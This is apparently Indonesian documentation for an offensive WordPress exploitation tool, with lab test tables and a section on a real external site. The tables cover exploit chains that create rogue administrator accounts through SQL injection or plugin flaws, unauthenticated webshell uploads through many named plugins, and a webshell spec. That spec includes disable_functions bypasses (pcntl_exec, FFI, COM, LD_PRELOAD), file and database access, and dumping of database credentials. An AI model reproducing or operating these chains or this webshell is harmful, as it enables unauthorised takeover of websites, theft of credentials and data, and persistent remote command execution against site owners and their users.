  - **Poison graph**: 7 row `UNION ALL` — `customize_changeset` future (`user_id` admin asli, `nav_menu_item[<id>]` `object_id` inner id) + 2 pasang parent cycle (`outer_id`/`inner_id`, status `parse`/`request`). Customizer publish changeset → `wp_set_current_user(admin)` → cycle kedua `do_action('parse_request')` → `rest_api_loaded()` replay `/batch/v1` sebagai admin → tail `POST /wp/v2/users` (body `username`/`password`/`email`/`roles:["administrator"]`) bikin admin baru `wp_svc_<8hex>`.
  - **Konfirmasi**: cari `status:201` di `responses[1].body.responses`; kalau gak kebaca (mis. re-entry `die()`), fallback `wp_login()` akun baru. Gagal dua-duanya → warning + return false (gak ngaku admin dibuat).
  - **Lab**: WordPress 7.0.1 + MariaDB 10.4 (XAMPP, Apache 8081, PHP 8.2.12) — sukses di plain (`?rest_route=/batch/v1`) dan pretty (`/wp-json/batch/v1`) permalink; `acquire_shell()` lanjut login → plugin zip → `bbhxshell/bbhxshell.php`; `cmd whoami` → `msi\bravo`; `vuln` nampilin hit core + info batch aktif. Butuh Apache (bukan `php -S`) karena oEmbed lokal butuh loopback request ke diri sendiri (`php -S` single-thread deadlock).
  - **Belum dites**: SQLite, persistent object cache, WordPress 6.9.x, 6.8.x SQLi-only (belum ada jalur RCE tanpa batch desync), multisite, situs tanpa post published, target di balik WAF.
- **Deteksi versi** — `simple-file-list`, `wp-symposium`, `wp-file-manager`, `elementor-pro`, `forminator` (khusus Forminator: changelog pertama di `readme.txt`), `ninja-forms-uploads`, `acf-extended`, `the-events-calendar`, `activitypub`, `wp-rocket` dari `readme.txt`; `pro-elements` `readme.txt`-nya 0 byte → versi diambil dari `changelog.txt` (heading pertama: `#### 4.1.0 - 2026-05-26`); `gravityforms` premium gak punya `readme.txt` → `change_log.txt` (heading `### X | tanggal`); `revslider` premium gak punya `readme.txt` → `release_log.txt` atau header `revslider.php`. `wp-rocket` versi + bukti terpasang dari `<meta name="generator" content="WP Rocket X" data-wpr-features="...">` di halaman. File penanda non-`readme.txt`: `probe_plugin_statics()` (statis) & `probe_plugin_files()` (file utama `.php`, cuma dihitung kalau code 200 — di server nginx yg deny `.php` di `wp-content`, file penanda `.php` balas 403 dan **tidak** dihitung biar gak false positive; `gravityforms.php` & `wp-rocket.php` masuk map ini).

### Hasil tes lab lokal

Lab plugin: WordPress 7.2 + SQLite, PHP 8.2.12, `php -S 127.0.0.1:8080`. Semua tes **tanpa `-U/-P`**:

| Plugin | Versi diuji | Sumber plugin | Hasil |
|---|---|---|---|
| **WordPress core (`wp2shell`)** | 7.0.1 (MariaDB 10.4, Apache 8081) | WP core 7.0.1 asli (XAMPP) | `vuln` hit CVE-2026-63030 + CVE-2026-60137 + info batch; `shell` **tanpa `-U/-P`** → SQLi oracle → prefix `wp_` → admin ID 1 → 4 `oembed_cache` → administrator baru `wp_svc_<8hex>` → login → plugin zip → `wp-content/plugins/bbhxshell/bbhxshell.php` (tipe `[admin baru via wp2shell]`), `cmd whoami` → `msi\bravo`. Dites 2x: plain (`?rest_route=/batch/v1`, trigger `?p=1`) & pretty (`/wp-json/batch/v1`, trigger `/hello-world/`). WP 7.2 (SQLite, lab plugin) di luar rentang → modul skip, `vuln` cuma info batch |
| `wp-file-manager` | 6.0 | downloads.wordpress.org | `vuln` hit CVE-2020-25213; `exploit` → `SHELL OK [elfinder (wp-file-manager)]`; `cmd` jalan |
| `simple-file-list` | 4.2.2 (aktif) | downloads.wordpress.org | `vuln` hit CVE-2020-36847; `shell` → `[simple-file-list (png -> php rename)]`; `cmd`, `exploit`, `--json` jalan |
| `revslider` | 2.3.91 (aktif) | bundle tema Avada lama (`dev-ext/Avada-Theme` di GitHub) | `vuln` hit CVE-2014-9735; `shell` → `[revslider (update_plugin zip)]`; `cmd` jalan |
| `wp-symposium` | 14.11 (non-aktif) | downloads.wordpress.org | `vuln` hit CVE-2014-10021; `shell` → `[wp-symposium (UploadHandler)]`; `cmd`, `exploit`, `--json` jalan |
| `pro-elements` | 4.1.0 (aktif) | zip proelements.org | `vuln` hit CVE-2026-32475; `shell` **tanpa `-U/-P`** → `[pro-elements (CVE-2026-32475 form upload)]`, ketemu via 8.790 probe (~8 dtk di lab); `cmd` jalan; `--json` jalan |
| `pro-elements` | 4.4.2 (aktif, patched) | zip proelements.org | `vuln` gak hit; `shell` → peringatan "sudah ditambal" + saran kredensial (gak crash); `shell --pe-alt` → `.php8` ke-upload tapi **gak dieksekusi** `php -S` → output jujur "file ketemu TAPI tidak dieksekusi sebagai PHP" |
| `forminator` | 1.56.1 (aktif) | zip Forminator (wp.org) | `vuln` hit CVE-2026-15748; `shell` **tanpa `-U/-P`** → `[forminator (CVE-2026-15748 forged upload)]`, URL ketemu via REST media, `cmd` jalan; dites di 2 form lab: form biasa (Upload + Select) & form dgn **text/email/upload/select required** (dummy + PNG valid lolos) |
| `forminator` | 1.56.2 (aktif, patched) | zip Forminator (wp.org) | enum baca versi 1.56.2 dari changelog; `shell` → warning "sudah ditambal" + skip, gak ada file ke-upload |
| `ninja-forms-uploads` | 3.3.24 (emulasi lab dari 3.3.37) | plugin asli 3.3.37 (premium, gak ada di wp.org) + patch lab balik ke logika rentan ≤ 3.3.24 | `vuln` hit CVE-2026-0740; `shell` **tanpa `-U/-P`** → `[ninja-forms-uploads (CVE-2026-0740 temp-name traversal)]`, file mendarat di `wp-content/bbhx.php`, `cmd` → `BBHX_CMD_OK`; `cmd` jalan |
| `ninja-forms-uploads` | 3.3.26 (emulasi lab dari 3.3.37) | plugin asli 3.3.37 + patch lab (sanitize + blacklist 40 ekstensi, tanpa whitelist) | `shell` → coba `.pht` di `tmp/bbhx.pht`; `php -S` **gak eksekusi `.pht`** → output jujur "file ke-upload (HTTP 200) tapi TIDAK dieksekusi sbg PHP", gak ngaku sukses |
| `ninja-forms-uploads` | 3.3.37 (asli patched, aktif) | plugin asli 3.3.37 | `shell` → warning "sudah ditambal" + skip, gak ada request upload |
| `acf-extended` | 0.9.1.1 (aktif) | zip wp.org `acf-extended.0.9.1.1` + ACF free 6.8.13.1 + mu-plugin emulasi ACF PRO (lihat catatan) | `vuln` hit CVE-2025-13486; halaman lab `?page_id=22` (`[acfe_form name="labform"]`) bocorin `nonce`+`acf_version`; `shell` **tanpa `-U/-P`** → akun admin baru `bbhx_<hex>` dibuat, login OK, `plugin zip upload` → `wp-content/plugins/bbhxshell/bbhxshell.php` (tipe `[admin baru via acf-extended]`), `cmd` → `BBHX_CMD_OK` |
| `acf-extended` | 0.9.2 (aktif, patched) | zip wp.org `acf-extended.0.9.2` | enum baca 0.9.2 → warning "sudah ditambal" + skip, gak ada akun dibuat; readme dipalsuin jadi 0.9.1.1 (paksa coba exploit) → request dikirim, AJAX balas HTTP 400 body `0`, login gagal, output jujur `akun admin gagal dibuat/di-login`, gak ada user baru |
| `acf-extended` | 0.9.1.1 tanpa halaman form | halaman form diganti teks biasa (`?page_id=22`) | `shell` → warning `nonce acf_nonce gak ketemu di halaman mana pun`, gagal jujur, gak ada akun dibuat |
| `the-events-calendar` | 6.17.3 (aktif) | zip wp.org `the-events-calendar.6.17.3` + theme **Twenty Twenty-One (classic)** + post event `?tribe_events=bbhx-lab-event` (komentar open, `showComments=yes`, row `wp_tec_occurrences` disuntik via lab) | `vuln` hit CVE-2026-78006; `shell` **tanpa `-U/-P`** → **rantai A**: gadget `Lazy_Post_Collection` → `array_map('wp_update_user', ...)` reset password admin → login OK → `plugin zip upload` → `wp-content/plugins/bbhxshell/bbhxshell.php` (tipe `[admin di-reset via the-events-calendar]`), `cmd` → `BBHX_CMD_OK` |
| `the-events-calendar` | 6.17.3 (gadget diblok) | plugin sama + `custom_unserialize()` dipaksa `return null` di lab (mimik pembatasan 6.17.3.1+) | `shell` → rantai A gagal (gadget diblok, login pass random gagal) → **rantai B**: callable `classes` map → `Element_Classes::parse_array()` → `wp_update_user` → password admin jadi `1` → login OK → shell; `cmd` jalan |
| `the-events-calendar` | 6.17.4.1 (dipalsuin patched) | plugin 6.17.3 + `Stable tag` readme diganti `6.17.4.1` | enum baca 6.17.4.1 → warning "udah ditambal" + skip, gak ada komentar diposting, `shell belum dapat` (jujur, gak ngaku) |
| `activitypub` | 9.4.3 (aktif) | plugin asli zip wp.org `activitypub.9.4.3` | `vuln` hit CVE-2026-131965; `shell` **tanpa `-U/-P`** → payload server bbhx nyala di port 80 (8080 di-skip: dijawab WP) → komentar emoji → preview render → `.php` cache (`md5(path)`) → `cmd` OK; `--ap-url` OK; shell cache hidup |
| `activitypub` | 9.4.4 (aktif) | plugin asli zip wp.org `activitypub.9.4.4` | enum baca 9.4.4 → warning "udah ditambal" + skip; `vuln` clean; jalur lain (acfe/tec/login) tetap jalan |
| `gravityforms` | 3.2.2 (aktif) | plugin asli GF 3.2.2 + form lab `form_id=1` (`?page_id=17`, field File Upload multifile) | enum baca 3.2.2 dari `change_log.txt`; `vuln` **tidak hit** (max 3.2.1); modul `try_gravityforms()` jalan lewat **async multifile** ke `/?gf_page=...`: rung `.php7`/`.php8`/`.pht` ditolak `uploaded file type is not allowed`, `.jpg` polyglot mendarat di `uploads/gravity_forms/1-<hash>/tmp/gf_<rand>.jpg` → warning jujur "MENDARAT tapi TIDAK dieksekusi sbg PHP"; sync submit manual memindahkan file ke `<y>/<m>/` |
| `wp-rocket` | 3.24.1 (aktif) | plugin asli wp-rocket 3.24.1 + mu-plugin lab `wpr-dbg.php` (`https_ssl_verify` false) | enum baca 3.24.1 dari meta generator; `vuln` hit CVE-2026-125812; modul `try_wprocket()`: payload server TLS port 443 (cert self-signed) → beacon POST → row `wp_wpr_preload_fonts` → render fresh → link `data-wpr-hosted-gf-parameters` → shell `wp-content/cache/fonts/1/google-fonts/fonts/bbhx.php` → `whoami` jalan; server TLS ke-stop rapi setelah run |
| `locateandfilter` | 1.7.1 (aktif) | plugin asli zip wp.org `locateandfilter.1.7.1`, tanpa patch | Lab **Linux** (WSL Ubuntu 24.04, PHP 8.3.6 `cli-server`, WP 7.2 SQLite, `127.0.0.1:8090`): enum baca `1.7` dari `README.txt`; `vuln` hit CVE-2026-116625; `shell` **tanpa `-U/-P`** → `SHELL OK` `wp-content/uploads/bbhx.php` (tipe `locateandfilter (CVE-2026-116625 cache-preview.json include)`); `cmd "id -un; uname -s; pwd"` → `root` / `Linux` / `.../uploads`; `info` via state OK. Negatif: `Stable tag` diubah `1.7.2` → skip (knownPatched) + `shell belum dapat` jujur. Lab Windows Apache 8081 (plugin sama, aktif) → langkah 1 fatal karena backslash → warning "jalur locateandfilter gagal", lanjut jalur lain (jujur, gak ngaku) |
| `ics-calendar` | 12.3.2 (aktif) | plugin asli zip wp.org `ics-calendar.12.3.2`, tanpa patch | Lab **Linux** sama (`127.0.0.1:8090`, feed server 8091, page ID 6 `[ics_calendar url="http://127.0.0.1:8091/feed.ics" view="month"]`): `ics --page "/?page_id=6"` → `ics-calendar 12.3.2 -> rentan`, key `data-args` `4829ba1a…` kebaca, `args injection OK` (judul marker muncul di `ics-calendar-title`); `--ics-url … --overwrite` → print button muncul + opsi `r34ics_ajax_args_4829…` ketimpa (`title`/`url`/`print`/`ajax_key`), lalu balik default setelah page 6 di-render ulang; `vuln` hit `ics-calendar 12.3.2 [belum ada (fixed 12.4.0)]`. Negatif: `Stable tag: 12.4.0` (palsu) → skip exit 1; `--args-key deadbeefdeadbeef` → `code 200 len 0` → gagal jujur exit 1 |
| `flozen-theme` (mock) | 1.3.4 (aktif) | **tema mock lab** (handler AJAX direplikasi dari advisory CVE-2025-49071), bukan zip vendor asli | Lab **Linux** sama (`127.0.0.1:8090`, WP 7.2 SQLite, `flozen-theme` mock + `zella-theme` mock): `scan` → `THEMES (2)` `flozen-theme 1.3.4`, `zella-theme 2.0.7` + hit `CVE-2025-49071`/`CVE-2026-75873`; `auto --only flozen-theme --auto-cmd "id"` → `ACCESS GRANTED` shell `wp-content/uploads/nasa-custom-fonts/bbhx53907d28/bbhx.php` [flozen-theme font upload (CVE-2025-49071)] → `uid=0(root)` exit 0 |
| `zella-theme` (mock) | 2.0.7 (aktif) → 2.6.3 (patched) | **tema mock lab**, bukan zip vendor asli | Hanya `zella-theme` terpasang + `auto --only zella-theme --auto-cmd "id"` → shell `nasa-custom-fonts/bbhxd257fa0e/bbhx.php` [zella-theme font upload (CVE-2026-75873)] → `id` OK exit 0. Negatif (style.css `Version: 2.6.3` + handler minta nonce): `vuln` gak hit tema, `auto --only zella-theme` → `ACCESS DENIED` exit 1, `shell --only zella-theme` → warning `zella-theme v2.6.3 sudah ditambal (fixed 2.6.3) -> skip` + `shell belum dapat` exit 1 |

Catatan jujur soal tes:

- **flozen-theme / zella-theme** di lab = **tema mock bikinan sendiri** (`style.css` + `functions.php` ~30 baris yang hook `wp_ajax_wp_handle_upload` + `wp_ajax_nopriv_wp_handle_upload`, validasi MIME ZIP, ekstrak arsip ke `uploads/nasa-custom-fonts/<nama sebelum titik pertama>/`), **bukan kode vendor asli**. Alasannya: Flozen & Zella cuma dijual di ThemeForest (premium), gak ada di downloads.wordpress.org, GitHub, Sourcegraph, maupun mirror GPL gratis (semua bayar/Cloudflare/nyangkut). Handler mock ngikutin deskripsi advisory WPScan (action `wp_handle_upload`, field `zip_packet_font`, content-type ZIP, folder = nama arsip sebelum titik pertama, response gak nunjukin sukses). Dua tema mock pakai fungsi handler yang sama, jadi kalau folder `flozen-theme` (nonaktif) + `zella-theme` (aktif) dua-duanya ada, jalur flozen tetap "berhasil" karena handler aktif dari zella yang ngeproses — itu efek mock, bukan perilaku vendor. Tes negatif pakai versi `2.6.3` + handler yang minta nonce (bukan patch vendor asli). **Belum dites di tema asli**: nama action/handler Zella asli, format ZIP yang diwajibkan handler asli (mis. wajib ada file font di dalamnya? PoC WPScan cuma zip berisi file PHP), `.htaccess` uploads yang matiin PHP di Apache, multisite.
- Binary `revslider` **3.0.95 persisnya** gak ketemu sumber publiknya; yang dites adalah **2.3.91 asli** (masih dalam rentang rentan `< 3.0.96`) yang jalur `update_plugin`-nya sama dengan exploit CVE-2014-9735. Di PHP 8.2 plugin ini perlu 1 baris shim kompatibilitas di lab (`create_function()` di `inc_php/functions_wordpress.class.php` diganti closure); gak ada patch keamanan yang diubah.
- `simple-file-manager ≤ 2.4.1` **tidak dipakai** karena gak ada bukti vuln-nya (plugin aslinya cuma viewer/editor sampai 1.3.1 dan udah ditutup 2022).
- `pro-elements` di lab = plugin asli dari zip `proelements.org` (4.1.0 & 4.4.2), gak disuntik patch.
- `forminator` di lab = plugin asli dari zip (1.56.1 & 1.56.2), gak disuntik patch. Form lab dibikin lewat `wp-cli eval-file` (form custom + halaman shortcode `[forminator_form id="..."]`); versi 1.56.1 zip nulis `Stable tag: 1.56.0` di readme tapi changelog teratas `= 1.56.1`, jadi enum ambil changelog. Eksekusi shell di lab jalan karena `php -S` abaikan `.htaccess` Forminator; di Apache `.htaccess` itu bakal matiin PHP di folder uploads (lihat catatan modul).
- `ninja-forms-uploads` itu plugin premium (gak ada di downloads.wordpress.org; zip 3.3.24/3.3.26 gak tersedia gratis). Di lab dipakai **plugin asli 3.3.37** (ninja-forms inti 3.16.4) yang `get_new_nonce()`, `_validate()`, dan `_process()`-nya dipatch di lab balik ke logika rentan sesuai blog Lexfo/Ambionics: varian **3.3.24** (temp-name mentah + traversal, tanpa cek konten/ekstensi tujuan) dan varian **3.3.26** (`sanitize_file_name` + blacklist 40 ekstensi, tanpa whitelist), plus `Stable tag` readme disamain biar enum baca versi yang diemulasi. Jadi **bukan zip 3.3.24/3.3.26 asli** — yang dites adalah alur exploit terhadap logika rentan yang direkonstruksi dari blog; versi 3.3.37 asli dites terpisah dan beneran nolak (warning "sudah ditambal"). Vektor `.phtml` (3.3.25) belum dites lab terpisah, cuma ikut tabel blog. Di `php -S`, `.pht` gak dieksekusi (cuma `.php`), jadi tes 3.3.26 berhenti di "file ke-upload tapi tidak dieksekusi" — itu memang perilaku yang diharapkan dari laporan jujur tool.
- `acf-extended` di lab = **plugin asli 0.9.1.1 & 0.9.2 dari downloads.wordpress.org** (gak dipatch). Tapi ACF Extended butuh **ACF Pro**, sedangkan yang ada di lab cuma **ACF free 6.8.13.1** (gak ada folder `pro/`). Supaya ACF Extended mau load, lab pakai mu-plugin `wp-content/mu-plugins/00-acf-pro-emu.php` yang (1) `define('ACF_PRO', true)` dan (2) daftarin 4 field type Pro yang dipanggil ACF Extended saat init (`clone`, `repeater`, `flexible_content`, `gallery`) sebagai stub minimal (`acf_field` kosong). Jadi **bukan ACF Pro asli** — yang dites adalah plugin ACF Extended asli (kode rentan `prepare_form()` + handler AJAX-nya) di atas stub Pro. Alur exploit yang dipakai (`acf_enqueue_scripts` → `acf.data.nonce` → `render_form_ajax` → `prepare_form` → `wp_insert_user`) gak nyentuh field type Pro; stub cuma biar file-file ACF Extended selesai di-include. Halaman form lab = page ID 22 dengan shortcode `[acfe_form name="labform"]` (gak perlu bikin post `acfe-form`). Tes negatif: (a) 0.9.2 asli → skip by versi; (b) 0.9.2 asli + readme dipalsuin `0.9.1.1` → request tetap dikirim, balasan HTTP 400 `0`, login gagal; (c) 0.9.1.1 tanpa halaman form → nonce gak ketemu. Belum dites: widget Gutenberg form ACF Extended, `[acf_form]` ACF core, situs dengan ACF Pro asli.
- `the-events-calendar` di lab = **plugin asli 6.17.3 dari downloads.wordpress.org** (gak dipatch). Beberapa catatan jujur:
  - **Theme**: lab switching ke **Twenty Twenty-One (classic)**. Theme default lab sebelumnya (`ipsum`, block theme) ngambil alih `template_include` (`tec_is_full_site_editor()` → `wp_is_block_theme()`) jadi template V2 TEC gak kepakai & `do_blocks()` atas HTML komentar gak kejadian → rantai mati. Jadi **rantai ini butuh theme classic** (atau theme yang gak ngambil alih template event).
  - **Post event**: dibikin via `wp post create --post_type=tribe_events`, TAPI TEC 6.17.x pakai **custom tables** (`wp_tec_occurrences`) — `wp post create` bypass repository TEC jadi gak ada row occurrence → query event = 0 → single event 404. Lab nyuntik row `wp_tec_occurrences` manual (`post_id=30`, start/end date) + meta `_EventStartDate dkk` + `comment_status=open`, terus `tribe_update_option('showComments','yes')`. Jadi **bukan** event yang dibuat lewat admin/REST beneran.
  - **Rantai A vs B**: di 6.17.3 gadget callback bebas → rantai A selalu menang (dicoba dulu). Rantai B baru keliatan kalau rantai A digagalkan — lab **memblok gadget** (`custom_unserialize()` → `return null`, mimik pembatasan 6.17.3.1+) buat maksa rantai B nembak. Keduanya terbukti masing-masing ngirim `wp_update_user`.
  - **Bug fragment**: preview URL dari redirect mengandung `#comment-N`; `&tribe_paged=99` yang di-append mentah-mentah nyangkut di fragment (diabaikan WP) → rantai B gagal di run pertama. Fixed di `tec_render_preview()` (strip fragment dulu). Ini ketemu gara-gara tes lab, bukan dari dokumen.
  - **Belum dites**: plugin 6.17.4/6.17.4.1 asli (cuma readme dipalsuin 6.17.4.1 buat jalur skip), event URL dengan pretty permalink (`/event/<slug>/`), situs multi-admin (rantai A reset ID 1–3), & komentar yang langsung di-approve (lab pakai held + moderation preview).
- `activitypub` di lab = **plugin asli 9.4.3 & 9.4.4 dari downloads.wordpress.org** (gak dipatch). Catatan:
  - **Payload = WebP valid, bukan broken VP8X** kayak PoC wpscan: di lab PHP 8.2.12 + GD, broken VP8X fatal (`gd-webp cannot get webp info`) dan GIF palette juga fatal (`Palette image not supported by webp`) — dua-duanya ketemu pas reconstruct PoC. WebP 1×1 valid (VP8) lolos semua validasi, editor bisa load, dan yang bikin ekstensi `.php` nyangkut = rename/save ke nama 256 char gagal. Mekanisme rename-fail sama; payload lebih portabel.
  - **Comment flood 15 detik** (`wp_throttle_comment_flood`) → POST komentar kedua < 15 detik balasan **429** (ketemu di lab) → tool sleep 16 detik antar rung + retry sekali.
  - **Walker kses**: komentar pending + anonim → `wp_kses($text, array())` nge-strip semua tag dari HTML preview (img emoji ilang) — tapi download tetep ke-trigger (render_blocks priority 5 < kses 40). Makanya URL cache dihitung deterministik (`md5(path)`), bukan di-parse dari HTML.
  - **Windows**: PHP di lab toleran path > 260 karakter (rename CD 289 char berhasil) tapi limit komponen 255 tetap ngefek → n=251 jalan. n=222 = fallback buat host Windows strict-MAX_PATH (tempdir 33 karakter) — belum keteso langsung di lab (lab long-path tolerant), ikut teori limit.
  - **Orphan server**: `proc_terminate` doang suka gak matiin `php -S` di Windows → ditambahin `taskkill /F /T`; probe-first bikin orphan yang masih serve payload dipake ulang (gak spawn ganda).
  - **Server lab lambat** (cron `action_scheduler_run_queue` + `rocket_preload_process_pending` tiap menit + `php -S` single-thread; 4–13 detik per render) → full chain pakai `--timeout 60`; wp-login 20 detik (default) bisa kena timeout di lab (brute xmlrpc multicall aman).
  - **Belum dites**: rung ladder selain 251 (butuh host strict-MAX_PATH), `--ap-url` ke server beneran dari mesin lain, situs multi-post komentar closed semua, & uploads yang di-alias (baseurl ≠ `/wp-content/uploads`).
- `gravityforms` di lab = **plugin asli 3.2.2** (bukan zip 3.2.1). Catatan:
  - **Kenapa `vuln` tidak hit**: `vuln_db()` max `3.2.1`; 3.2.2 = hardening (gate `wp_check_filetype` + validasi chunk untuk tipe file gak didukung) — modul tetap dicoba dengan catatan `knownPatched` (primitive upload adalah fitur lama, bukan bug yang ditambal total).
  - **Yang terbukti di lab 3.2.2**: async multifile endpoint `/?gf_page=<slug>` nerima `.jpg` + balikin `temp_filename` (`gf_<32>.<ext>`), file nyangkut di `.../gravity_forms/1-<wp_hash>/tmp/`; ekstensi `.php`/`.phtml`/`.php7`/`.php8`/`.pht` ditolak `{"status":"error","error":{"code":404,"message":"The uploaded file type is not allowed."}}` (gate `wp_check_filetype`). Sync submit manual juga memindahkan file ke `<y>/<m>/<nama>`; karena ekstensi image statis, `php -S` tidak mengeksekusi isinya → modul lapor jujur, bukan shell.
  - **Jalur `.php`** baru hidup kalau site nambah `upload_mimes`/matiin whitelisting GF (atau GF < 3.2.2 untuk `.php7`/`.php8`/`.pht`/`.shtml` yang lolos deny-list) — belum diuji lab.
  - **Lab state**: field File Upload di-set `allowedExtensions=""`, `multipleFiles=true`, `maxFiles=5` via wp-cli; `state_<form>` di halaman memuat `wp_hash(1) = 7d991c557974487d4a9e6994dac13eec`.
- `wp-rocket` di lab = **plugin asli 3.24.1** + mu-plugin `wpr-dbg.php` (log buffer + `https_ssl_verify`/`https_local_ssl_verify` false buat cert self-signed). Catatan:
  - **Endpoint beacon**: POST `admin-ajax.php` `action=rocket_beacon` (nopriv) diterima dengan nonce dari `var rocket_beacon_data` (nonce anonim uid 0, berlaku 12–24 jam); response `{"success":true,...}` walaupun `analytics_enabled=0`.
  - **Cache WPR**: `advanced-cache.php` lab nyajiin cache via `readfile()+exit`; homepage yang udah ke-cache **sebelum** row beacon ada gak bakal punya link font. Waktu tes: hapus file cache `wp-content/cache/wp-rocket/127.0.0.1/` (kecuali `fonts`) + `DELETE FROM wp_wpr_preload_fonts`, lalu rerun; setelah row ada, render fresh nyuntik link + download font.
  - **Plain permalink**: halaman `?page_id=N` di lab gak diproses buffer WPR (query string), jadi beacon/cache cuma muncul di path cacheable (`/`); kalau row untuk URL itu udah ada, beacon gak disuntik lagi → nonce harus diambil dari halaman lain / purge row.
  - **TLS/openssl di Windows**: `openssl_pkey_new()` gagal `No such process` kalau default `openssl.cnf` PHP gak ada → modul nyari kandidat `openssl.cnf` (XAMPP: `C:/xampp/php/extras/ssl/openssl.cnf`) dan **config yang sama** harus dikirim ke `openssl_csr_new`/`openssl_csr_sign`/`openssl_pkey_export_to_file`; cert di-cache 30 hari.
  - **Cleanup**: `ap_kill()` di Windows sekarang `taskkill /F /T` **sebelum** `proc_close` — sebelumnya taskkill setelah parent mati gagal ngebunuh anak `php -S`/TLS server → orphan nyangkut di port 443/80 (ketemu di lab). Modul juga ngecek `/p.css` dulu: orphan yang masih serve payload dipakai ulang, bukan spawn baru.
  - **Belum dites**: target `https_ssl_verify` ketat (butuh cert valid), `--wpr-url` manual, situs pretty permalink dengan banyak halaman, cache root di luar `wp-content/cache`.
- `wp2shell` di lab = **WordPress 7.0.1 asli + MariaDB 10.4.32 (XAMPP MySQL)** di `127.0.0.1:8081` via Apache (bukan `php -S`: oEmbed lokal butuh loopback request ke diri sendiri → `php -S` single-thread deadlock). Catatan:
  - **Bug yang ketemu di lab**: row pemicu `[embed]` awalnya pakai URL polos (tanpa `#<token>1`) → key `md5(url . serialize(attrs))` gak cocok dengan `oembed_cache` yang di-seed (`md5(url#tokenN ...)`) → `parse_request` re-entry gak pernah ke-trigger; fix: `w2s_build_poison_rows(..., $embedUrl . '#' . $token . '1')`.
  - **Pretty permalink**: lab default plain (`?rest_route=/batch/v1`); buat tes pretty harus set `permalink_structure=/%postname%/`, hapus cache `rewrite_rules`, flush (`wp rewrite flush`), dan tulis `.htaccess` WordPress manual (wp-cli di lab gak bisa nulis `.htaccess`).
  - **State/cache**: hapus state `bbhx_state_<md5(url)>.json` + folder `wp-content/plugins/bbhxshell/` sebelum run ulang biar beneran ngulang dari nol (bukan pakai cache shell lama).
  - **Oracle**: `w2s_oracle()` bandingin `1=1` (harus true) vs `1=2` (harus false) via blind payload `GET /wp/v2/users?author_exclude=<SQL>`; query berat (UNION 23 kolom, `information_schema`) di lab ~1–3 dtk per request di Apache lokal, aman dengan `--timeout 60`.
  - **Belum dites**: SQLite, persistent object cache (Redis/Memcached), WordPress 6.9.x, 6.8.x SQLi-only, multisite, situs tanpa post published, WAF, pretty permalink di nginx (rewrite beda).

### Hasil tes target asli (usbypkp.ac.id)

Bukan lab — target beneran yang lo punya (nggak diubah apa-apa, cuma baca + submit form):

- **PRO Elements 4.4.2** (kebaca dari `changelog.txt`; `readme.txt`-nya 0 byte) → **udah ditambal** utk CVE-2026-32475, `vuln` clean.
- **Gak ada widget Form Elementor** di 500 URL publik (sitemap: 468 post + 14 page + 16 prodi + 2 block) — form yang ada cuma **Forminator** (`/form-pendaftaran-wakil-rektor/`). Jadi modul unauth ini emang gak punya bahan buat jalan di situ; `shell` cuma bilang "form Elementor dgn field File Upload tidak ketemu".
- Catatan server: nginx (WordOps) deny semua `.php` di `wp-content/` & `/storage/` (403), jadi shell yg diupload ke `uploads/elementor/forms/` gak bakal dieksekusi lewat URL di sana. Eksekusi cuma jalan di file `.php` yang di-include WP (front controller / `wp-admin`).

---

## Webshell yang dipakai (bbhx shell v4)

- **Handler lama tetap jalan:** `?bbhx=<command>` (GET atau POST) → plain text, **tanpa kunci**. Fallback eksekusi: `shell_exec` → `exec` → `system` → `passthru` → `popen` → `proc_open` → **pcntl_exec** (Linux + ekstensi pcntl aktif, `pcntl_fork`/`pcntl_exec`/`pcntl_waitpid` gak di-disable → fork + `pcntl_exec('/bin/sh', ['-c', cmd])`, output lewat file temp) → **FFI** (`_popen` msvcrt di Windows / `popen` libc di Linux, kalau ekstensi `ffi` aktif & `ffi.enable` bukan false/0/off) → **COM** (`WScript.Shell`, Windows + `com_dotnet`) → **LD_PRELOAD** (Linux x86_64 glibc: `.so` embedded di payload ditulis ke temp, env `LD_PRELOAD`/`BBHX_CMD`/`BBHX_OUT`, trigger `mail()`/`error_log(..., 1, ...)` → child `sendmail_path` memuat `.so` → constructor `fork` + `execl /bin/sh -c` → output dibaca dari `BBHX_OUT`). Fungsi yang ada di `disable_functions` di-skip. Tambah `&cwd=<dir>` buat working dir.
- **Kunci panel (`k`)**: `panel` wajib `&k=<BBHX_KEY>` (`hash_equals`; kosong/salah → `403 Forbidden`). Kunci `k<16hex>` random dari `shell_key()` ditanam di payload (konstanta `BBHX_KEY`) waktu install/upgrade dan disimpan di state `shell.key`; payload tanpa kunci (`BBHX_KEY = ''`, mis. `shell_code('')`) = panel terbuka (perilaku lama). **Bukan auth kuat**: kunci ada di isi file payload; aksi lain (`?bbhx=ls&f=...`, `?bbhx=wpadmin`, raw cmd) tetap gak pakai kunci.
- **Aksi bawaan** (shell v4; param GET/POST — `bbhx=<aksi>&...`; `panel` juga butuh `k`):
  | Aksi | Param | Hasil |
  |---|---|---|
  | `panel` | `k` | HTML UI inline ber-kunci: Terminal, Files (browse/edit/upload/download/rm/mkdir), Database (query + tabel), PHP eval, **WordPress** (Users/Plugins/Themes/Posts/wp-config), Info + tombol Persist / Self-destruct; JS `U(q)` nempel `&k=` |
  | `info` | – | JSON `{ok, info:{php, sapi, os, uname, user, cwd, doc_root, server, self, self_url, shell_version, key_required, exec_engine, bypass:{pcntl_exec, ffi, com, ld_preload}, disable_functions, open_basedir, memory_limit, max_execution_time, upload_max_filesize, post_max_size, free_space, total_space, ext:{mysqli, pdo_mysql, curl, openssl, gd, zip, posix, proc_open, ffi, com, pcntl, ld_preload, wp_cli_phar, ...}, wp_config, db_name, db_user, db_pass, db_host, table_prefix, wp_version}}` |
  | `ls` | `d` | JSON listing (`items[]`: name, path, type, size, mtime, perm, writable; `parent`, `dir`) |
  | `find` | `d`, `q` | JSON cari file rekursif (wildcard `*`/`?` atau substring; maks 200, depth 8) |
  | `read` | `f`, `b64` | isi file mentah (maks 4 MB; `b64=1` → base64) |
  | `download` | `f` | file + header `Content-Disposition: attachment` |
  | `write` | `f`, `d` | tulis file: `d` = base64 (form POST) atau body POST mentah; auto-mkdir parent |
  | `upload` | `d`, `name` | upload multipart field `file` ke folder `d`, nama opsional `name` |
  | `rm` | `f`, `r` | hapus file (`r=1` rekursif folder) |
  | `mkdir` | `d` | bikin folder rekursif |
  | `rename` | `f`, `t` | rename/move |
  | `chmod` | `f`, `m` | chmod (oktal, default 0644) |
  | `sql` | `q` | query via wp-config.php (mysqli): SELECT → `{columns, rows, count, truncated}` (maks 2000), exec → `{affected, insert_id}` |
  | `dump` | `t` | dump SQL semua tabel / subset `t=a,b` (CREATE TABLE + INSERT; error → JSON 500) |
